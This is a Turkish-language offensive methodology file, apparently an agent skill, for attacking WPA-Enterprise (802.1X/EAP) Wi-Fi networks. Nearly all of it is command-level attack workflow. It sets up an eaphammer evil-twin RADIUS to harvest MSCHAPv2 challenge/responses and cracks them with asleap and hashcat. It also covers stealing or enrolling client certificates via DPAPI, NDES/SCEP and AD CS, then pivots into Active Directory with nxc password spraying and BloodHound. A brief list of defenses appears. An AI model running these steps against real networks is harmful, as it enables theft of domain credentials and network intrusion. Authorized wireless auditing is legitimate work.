---
name: offensive-wpa-enterprise
description: "WPA/WPA2/WPA3-Enterprise (802.1X / EAP) saldırı metodolojisi — EAP yöntem tespiti (PEAP-MSCHAPv2, EAP-TTLS, EAP-TLS, EAP-GTC, EAP-PWD, EAP-FAST), kimlik bilgisi yakalamak için eaphammer ile sahte RADIUS (evil-twin RADIUS) saldırıları, MSCHAPv2 sorgu-yanıt (challenge-response) kırma, EAP-TLS istemci sertifikası hırsızlığı yolları (DPAPI, NDES, AD CS otomatik kayıt), istemci doğrulama atlatmaları (eksik sunucu sertifikası doğrulaması, eksik CN sabitleme, BYOD yapılandırma hataları) ve kırılan etki alanı kimlik bilgileriyle Active Directory'ye sıçrama. Ağın 802.1X ile doğrulandığı kurumsal Wi-Fi denetimlerinde kullanılır."
---

# WPA-Enterprise (802.1X / EAP) Saldırıları

Kurumsal Wi-Fi, kimlik doğrulamasını genellikle Active Directory (AD) ile entegre çalışan bir RADIUS sunucusuna devreder. Ortada sabit bir PSK parolası yoktur. Bunun yerine saldırı; istemcinin sunucu sertifikasına olan güvenine, iç EAP protokolünün kriptografik zayıflıklarına veya sertifika dağıtım süreçlerine odaklanır.

## Hızlı İş Akışı

1. İşaretçi (beacon) çerçeveleri ve ilk EAP-Request/Identity paketlerinden EAP yöntemini belirleyin
2. MSCHAPv2 tabanlı ise (PEAP, TTLS): sorgu-yanıt paketlerini yakalamak için sahte RADIUS kurun
3. EAP-TLS ise: sertifika dağıtım veya yerel depolama yollarını hedefleyin
4. Yakalanan MSCHAPv2 özetlerini çevrimdışı kırın → AD kullanıcı adı ve parolası
5. Kurumsal etki alanına (Active Directory) sıçrayın (bkz. `offensive-active-directory` ve `offensive-network`)

---

## EAP Yöntemini Belirleme

```bash
# Monitör modunda 802.1X el sıkışmasını izleme
sudo tshark -i wlan0mon -Y "eapol || eap" -V

# Veya airodump ile yakalayıp analiz edin
sudo airodump-ng wlan0mon -c <ch> --bssid <BSSID> -w eap_capture
# İstemci bağlandığında EAP-Request/Identity ve Type alanlarını inceleyin
```

| EAP Türü | Tanımlayıcı | Yaygın İç Protokol |
|---|---|---|
| 13 | EAP-TLS | İstemci + sunucu sertifikaları |
| 17 | LEAP | Eski Cisco protokolü (zayıf) |
| 21 | EAP-TTLS | MSCHAPv2 / PAP / CHAP / GTC |
| 25 | PEAP | MSCHAPv2 (PEAPv0/MS) / GTC (PEAPv0/Cisco) |
| 43 | EAP-FAST | MSCHAPv2 (PAC korumalı) |
| 47 | EAP-PWD | Dragonblood sınıfı yan kanal araştırmaları |

## Sahte RADIUS Saldırısı (PEAP-MSCHAPv2 / TTLS-MSCHAPv2)

Kurumsal kablosuz ağlara yönelik en yaygın saldırı yoludur:

```bash
# eaphammer — otomatik sahte AP + RADIUS
eaphammer --cert-wizard                          # ilk çalıştırmada kendinden imzalı sertifika üret
eaphammer -i wlan0 \
  --essid CorpWiFi \
  --bssid AA:BB:CC:DD:EE:FF \
  --auth wpa-eap \
  --creds
```

Bir istemci bağlandığında eaphammer konsoluna şu veriler düşer:

```
[*] User: corp.local\jdoe
[*] Challenge: 1122334455667788
[*] Response: aabbccdd...
```

Çevrimdışı parola kırma:

```bash
# asleap — MSCHAPv2 sorgu/yanıt kırma aracı
asleap -C 1122334455667788 -R aabbccdd... -W rockyou.txt

# Veya hashcat mod 5500 (NetNTLMv1 / MSCHAPv2)
hashcat -m 5500 hash.txt rockyou.txt -r OneRuleToRuleThemAll.rule
```

Yakalanan yanıt kriptografik olarak NetNTLMv1'e eşdeğerdir — DES anahtar zayıflıkları nedeniyle gökkuşağı tabloları (rainbow tables) ile kesin olarak kırılabilir.

## Sahte RADIUS Neden Başarılı Olur?

MSCHAPv2 iç değişimi, istemci ile RADIUS sunucusu arasındaki bir TLS tüneli içinde gerçekleşir. Eğer istemci şunları doğrulamazsa:
- RADIUS sunucu sertifikasının güvenilir CA zincirini (çoğu BYOD cihazı)
- RADIUS sunucu sertifikasındaki CN / SAN alanını

Bu durumda kendinden imzalı sertifika kabul edilir, TLS tüneli saldırganın sahte RADIUS'u ile kurulur ve MSCHAPv2 kimlik doğrulaması saldırganın gözü önünde gerçekleşir.

**Savunma Önlemleri:**
- GPO ile sunucu sertifikası doğrulamasını zorunlu kılmak
- Güvenilen CA'yı ve RADIUS sunucu CN değerini istemcilerde açıkça sabitlemek
- BYOD cihazlar için SCEP/Intune üzerinden ayarları kilitli profiller dağıtmak

## İstemci Doğrulama Atlatmaları (Supplicant Bypass)

### Windows Ortamı

Ağ profili XML dosyasındaki kritik alanlar:

```xml
<ServerValidation>
  <DisableUserPromptForServerValidation>true</DisableUserPromptForServerValidation>
  <ServerNames>radius.corp.local</ServerNames>
  <TrustedRootCA>...thumbprint...</TrustedRootCA>
</ServerValidation>
```

Eğer `ServerNames` boş bırakılmışsa veya joker karakter (`*`) içeriyorsa sahte RADIUS başarılı olur.

### Mobil ve BYOD Cihazlar (iOS / macOS / Android)

Manuel bağlantılarda kullanıcılar ilk bağlantıda çıkan sertifika uyarısında genellikle "Güven" butonuna tıklar. Bir kez tıklandığında cihaz saldırganın sertifika özetine süresiz güvenir.

## EAP-TLS Hedefleri

EAP-TLS parola yerine istemci sertifikalarını kullanır — ağ trafiğinden kırılabilecek bir parola geçmez. Saldırı vektörleri:

### Kullanıcı Profilinden Sertifika Çalma

- Windows üzerinde DPAPI ana anahtarı ile şifrelenmiş sertifikalar (`%APPDATA%\Microsoft\SystemCertificates\My\Certificates\`)
- macOS Anahtar Zinciri (Keychain) erişimi
- Android KeyStore — root erişimi ve Frida kancaları (`offensive-mobile`)

### NDES / SCEP Yanlış Yapılandırmaları

Ağda sertifika dağıtımı için SCEP kullanılıyorsa:

```bash
# NDES uç noktasını keşfet
curl -I http://ndes.corp.local/certsrv/mscep/mscep.dll

# Sızan veya zayıf sorgu parolasıyla sertifika kaydı yap
sscep enroll -c ca.crt -k client.key -r request.csr \
  -u http://ndes.corp.local/certsrv/mscep/mscep.dll \
  -l client.crt -E 3des -S sha1
```

### Aşırı İzinli AD CS Şablonları

Client Authentication şablonunda `Enroll` iznine sahip etki alanı kullanıcıları kendi sertifikalarını üretebilir (ESC1 saldırıları — bkz. `offensive-active-directory`).

## Parola Kırıldıktan Sonra İç Ağa Sıçrama (Pivot)

Kırılan bir MSCHAPv2 sonucu elde edilen `corp.local\jdoe : Parola123!` bilgisiyle:

```bash
# Active Directory üzerinde doğrula
nxc smb dc.corp.local -u jdoe -p 'Parola123!' -d corp.local

# Diğer sistemlere karşı parola püskürtme (spray)
nxc smb 10.0.0.0/24 -u jdoe -p 'Parola123!' -d corp.local

# BloodHound ile ilk etki alanı keşfi
bloodhound-python -d corp.local -u jdoe -p 'Parola123!' -ns dc.corp.local -c All
```

## Doğrulama Kontrol Listesi

```bash
# 1. EAP yöntemini belirle
sudo tshark -i wlan0mon -Y "eap" -V | grep -E "(Type:|Identity)"

# 2. eaphammer ile sahte RADIUS başlat
eaphammer --cert-wizard
eaphammer -i wlan0 --essid <CorpWiFi> --bssid <BSSID> --auth wpa-eap --creds

# 3. İstemciler bağlandıkça MSCHAPv2 sorgu/yanıt verilerini yakala
# 4. Hashcat veya asleap ile çevrimdışı kır
hashcat -m 5500 hash.txt rockyou.txt -r OneRuleToRuleThemAll.rule

# 5. Etki alanında kullanıcıyı doğrula ve AD adımlarına geç
nxc smb <dc> -u <user> -p <pass> -d <domain>
```

---

## Temel Referanslar

- eaphammer: github.com/s0lst1c3/eaphammer
- asleap: willhackforsushi.com/asleap
- RFC 3748 (EAP), RFC 5216 (EAP-TLS)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
